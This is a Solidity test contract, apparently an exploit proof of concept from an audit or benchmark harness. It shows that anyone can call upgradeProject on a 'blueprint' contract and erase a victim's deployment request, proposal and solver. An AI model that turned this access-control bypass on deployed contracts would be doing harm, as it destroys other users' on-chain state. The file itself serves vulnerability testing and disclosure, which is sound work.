// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_153_L10_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0x1234);
    address internal constant WORKER = address(0x5678);
    address internal constant ATTACKER = address(0xBEEF);

    bytes32 internal constant PROJ = keccak256("L10-project");
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER = "serverURL";
    string internal constant PROOF = "base64Proof";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 requestID = _createDeployment();
        _acceptAndProve(requestID);

        (,, bytes32[] memory beforeIds) = blueprint.getProjectInfo(PROJ);
        assertEq(beforeIds.length, 1, "deployment request not active before attack");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", PROJ);
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (address solver, bytes32 proposalId, bytes32[] memory afterIds) = blueprint.getProjectInfo(PROJ);
        assertEq(afterIds.length, 0, "deployment request not cleared");
        assertEq(proposalId, bytes32(0), "proposal request not cleared");
        assertEq(solver, address(0), "solver not cleared");
    }

    function _createDeployment() private returns (bytes32 requestID) {
        vm.prank(VICTIM);
        requestID = blueprint.createProjectIDAndDeploymentRequest(PROJ, PROPOSAL, SERVER);
    }

    function _acceptAndProve(bytes32 requestID) private {
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(PROJ, requestID);

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(PROJ, requestID, PROOF);
    }
}
